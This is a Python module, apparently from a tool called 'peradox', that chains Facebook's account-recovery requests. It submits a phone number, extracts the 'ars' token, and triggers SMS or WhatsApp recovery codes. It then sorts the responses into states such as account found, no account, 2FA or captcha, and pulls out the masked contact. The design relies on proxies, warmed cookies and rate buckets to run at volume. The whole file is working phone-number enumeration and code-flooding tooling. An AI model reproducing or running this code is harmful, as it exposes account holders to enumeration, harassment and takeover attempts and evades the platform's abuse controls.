"""The trigger-only chain: identify, then initiate. Two requests, no browser."""

from __future__ import annotations

import re
from dataclasses import dataclass

import httpx

from peradox.engine.geo import GeoProfile
from peradox.engine.pool import Session

IDENTIFY = "https://m.facebook.com/login/identify/"
INITIATE_HOSTS = (
    "https://www.facebook.com/ajax/recover/initiate/",
    "https://m.facebook.com/ajax/recover/initiate/",
)

_ARS_JSON = re.compile(r'"ars"\s*:\s*"(\d+)"')
_ARS_HTML = re.compile(r'name="ars"\s+value="(\d+)"')
_NO_ACCOUNT = re.compile(
    r"couldn't find your account|could not find your account|no account found|"
    r"not find your account|no search results",
)
_CONFIRMED = re.compile(r"sent a code|we sent|enter the code|code sent|confirmation code")
_MASKED = re.compile(r"(\+\d[\d\s\u2022*]{5,}\d|[\w.+-]+@[\w.-]+\.[a-z]{2,})", re.I)

RETRYABLE = frozenset({"RATE_LIMITED", "PROXY_FAIL", "UNKNOWN"})
TERMINAL = frozenset({"OK_SMS", "NO_ACCOUNT", "CHECKPOINT", "2FA", "CAPTCHA"})
RM_ORDER = ("sms", "whatsapp")


@dataclass(frozen=True)
class Outcome:
    state: str
    masked: str | None = None
    detail: str | None = None


def parse_ars(body: str) -> str | None:
    """`ars` lives in JSON when __a=1, in HTML otherwise. Accept both."""
    body = body.removeprefix("for (;;);")
    match = _ARS_JSON.search(body) or _ARS_HTML.search(body)
    return match.group(1) if match else None


def mask(body: str) -> str | None:
    """Pull the masked contact out of the confirmation sentence only."""
    lowered = body.lower()
    anchor = -1
    for marker in ("sent a code", "we sent", "enter the code"):
        found = lowered.find(marker)
        if found != -1:
            anchor = found
            break
    window = body[anchor:anchor + 240] if anchor >= 0 else body[:400]
    match = _MASKED.search(window)
    return match.group(1).strip() if match else None


def classify(status: int, body: str, location: str | None) -> Outcome:
    """Structure first. Text only as a fallback."""
    loc = (location or "").lower()
    lowered = body.removeprefix("for (;;);").lower()

    if status == 429 or "temporarily blocked" in lowered or "please try again later" in lowered:
        return Outcome("RATE_LIMITED")
    if status == 400:
        return Outcome("UNKNOWN", detail="initiate 400")
    # Locale-independent success signal: a redirect into the code step.
    if status in (301, 302, 303) and "recover/code" in loc:
        return Outcome("OK_SMS", mask(body))
    if "checkpoint" in loc or "confirm your identity" in lowered:
        return Outcome("CHECKPOINT")
    if _CONFIRMED.search(lowered):
        return Outcome("OK_SMS", mask(body))
    if _NO_ACCOUNT.search(lowered):
        return Outcome("NO_ACCOUNT")
    if "authenticator" in lowered or "two-factor" in lowered or "two factor" in lowered:
        return Outcome("2FA")
    if "captcha" in lowered:
        return Outcome("CAPTCHA")
    return Outcome("UNKNOWN")


class Trigger:
    """Executes the two-request chain through one warm session."""

    def __init__(self, timeout: float) -> None:
        self.timeout = timeout

    async def run(self, session: Session, number: str, geo: GeoProfile) -> Outcome:
        client = session.client
        if client is None:
            return Outcome("PROXY_FAIL", detail="no client")

        # `datr` is what makes the ajax call legitimate; without it FB 400s.
        if not client.cookies.get("datr"):
            await session.warm()

        await session.bucket.take()
        try:
            # follow_redirects=False: a 302 here IS the answer, and following it
            # replaces the body that carries `ars`.
            first = await client.post(
                f"{IDENTIFY}?ctx=recover&locale={geo.locale}",
                data={"ctx": "recover", "email": number, "did_submit": "Search"},
                follow_redirects=False,
            )
        except (httpx.ProxyError, httpx.ConnectError, httpx.ConnectTimeout):
            return Outcome("PROXY_FAIL", detail="connect")
        except (httpx.ReadTimeout, httpx.RemoteProtocolError):
            return Outcome("PROXY_FAIL", detail="timeout")
        except httpx.HTTPError as exc:
            return Outcome("UNKNOWN", detail=f"{type(exc).__name__}")

        if first.status_code == 429:
            return Outcome("RATE_LIMITED")

        location = first.headers.get("location")
        body = first.text
        ars = parse_ars(body)

        if ars is None:
            lowered = body.lower()
            if _NO_ACCOUNT.search(lowered):
                return Outcome("NO_ACCOUNT")
            if first.status_code in (301, 302, 303):
                if "checkpoint" in (location or "").lower():
                    return Outcome("CHECKPOINT")
                if "recover/code" in (location or "").lower():
                    return Outcome("OK_SMS", mask(body))
                return Outcome("CHECKPOINT", detail="redirect, no ars")
            if _CONFIRMED.search(lowered):
                return Outcome("OK_SMS", mask(body))
            if "captcha" in lowered:
                return Outcome("CAPTCHA")
            return Outcome("UNKNOWN", detail="no ars in identify body")

        outcome = Outcome("UNKNOWN", detail="initiate exhausted")
        for rm in RM_ORDER:
            for host in INITIATE_HOSTS:
                await session.bucket.take()
                try:
                    second = await client.post(
                        f"{host}?ars={ars}&rm={rm}&spc=0&fl=default_recover&wsr=0&__a=1",
                        data={"recover_method": rm, "rm": rm, "ars": ars},
                        follow_redirects=False,
                        headers={"X-Requested-With": "XMLHttpRequest"},
                    )
                except (httpx.ProxyError, httpx.ConnectError, httpx.ConnectTimeout):
                    return Outcome("PROXY_FAIL", detail="connect on initiate")
                except (httpx.ReadTimeout, httpx.RemoteProtocolError):
                    return Outcome("PROXY_FAIL", detail="timeout on initiate")
                except httpx.HTTPError as exc:
                    return Outcome("UNKNOWN", detail=f"{type(exc).__name__}")

                outcome = classify(
                    second.status_code, second.text, second.headers.get("location")
                )
                if outcome.state == "UNKNOWN" and second.status_code == 400:
                    # Same ars on the other host, then move to the next channel.
                    continue
                return outcome
        return outcome